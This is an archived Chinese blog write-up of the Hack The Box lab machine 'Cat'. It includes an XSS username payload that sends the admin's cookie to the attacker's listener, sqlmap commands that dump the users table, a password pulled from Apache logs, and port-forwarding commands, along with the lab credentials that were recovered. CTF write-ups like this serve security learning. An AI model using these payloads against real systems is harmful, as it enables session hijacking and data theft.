---
title: HTB-Cat
author: xyaxxya
blog_name: Yiyi
blog_url: https://xyaxxya.github.io/
source_url: https://xyaxxya.github.io/posts/54ae0e11.html
published_at: '2025-03-20'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- 渗透
summary: fscan dirsearch扫到git泄露 githacker拉下来 注册账号后发现这里可能有漏洞点 审计代码 这里对出了照片的其他选项做了过滤，因此可以从照片入手 貌似是对MIME头做了检验 下面还有一个白名单 那好像不大好注了
  看看别的 在view cat看到打印了这么…
license: 版权归原作者所有
content_hash: sha256:2dc10574647635194d381424b267710752b1ae301af13c5a3b5373f793a74512
---

> **原文标题**：HTB-Cat
> **作者 / 博客**：xyaxxya（[Yiyi](https://xyaxxya.github.io/)）
> **原文链接**：<https://xyaxxya.github.io/posts/54ae0e11.html>
> **发布日期**：2025-03-20 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

fscan

![image-20250320142437964](./images/01.png)

dirsearch扫到git泄露

![image-20250320134851916](./images/02.png)

githacker拉下来

![image-20250320135711962](./images/03.webp)

注册账号后发现这里可能有漏洞点

![image-20250320140347556](./images/04.webp)

审计代码 这里对出了照片的其他选项做了过滤，因此可以从照片入手

![image-20250320140624125](./images/05.webp)

貌似是对MIME头做了检验

![image-20250320140836532](./images/06.webp)

![image-20250320140824376](./images/07.webp)

下面还有一个白名单

![image-20250320141415202](./images/08.webp)

那好像不大好注了

看看别的

在view_cat看到打印了这么多内容

![image-20250320142248699](./images/09.webp)

其中这几个在前面看到是被waf过滤过的

![image-20250320142242114](./images/10.webp)

那么就可以从用户名入手

text复制

```
<img src=1 onerror=this.src="http://10.10.16.35:4444/?yiyi="+encodeURIComponent(document.cookie)>
```

注册登录后注册一只猫

得到审核人员的cookie

![image-20250320144421526](./images/11.png)

替换cookie进入管理员面板

![image-20250320144537274](./images/12.webp)

继续审计accept_cat部分的代码，发现没有太多防护措施 且通过config可以看出是sqlite

![image-20250320144734202](./images/13.webp)

尝试sqlmap注入一下

text复制

```
python sqlmap.py -r C:\Users\31702\Desktop\tmp\req.txt --dbms=SQLite --tables --batch --level=5
python sqlmap.py -r C:\Users\31702\Desktop\tmp\req.txt --dbms=SQLite -T users --dump --batch --level=5
```

得到

text复制

```
rosamendoza485@gmail.com      ac369922d560f17d6eeb8b2c7dec498c
rosamendoza485@gmail.com      soyunaprincesarosa
```

![image-20250320150202493](./images/14.webp)

登录

![image-20250320150336904](./images/15.webp)

这里跟着wp学到思路了

查看apache日志 拿到axel的密码

text复制

```
cat /var/log/apache2/access.log | grep axel
aNdZwgC4tI9gnVXv_e3Q
```

![image-20250320151014459](./images/16.webp)

切换用户得到user.txt

开启了3000端口 将其穿出来

![image-20250320151521335](./images/17.webp)

text复制

```
gost -L=tcp://:3000/10.10.11.53:2222
./gost -L=tcp://:2222/127.0.0.1:3000
```

也可以用ssh转发

text复制

```
ssh  rosa@cat.htb -L 3000:127.0.0.1:3000
```

![image-20250320152349390](./images/18.webp)

后面把25端口也穿出来打`CVE-2024-6886`即可
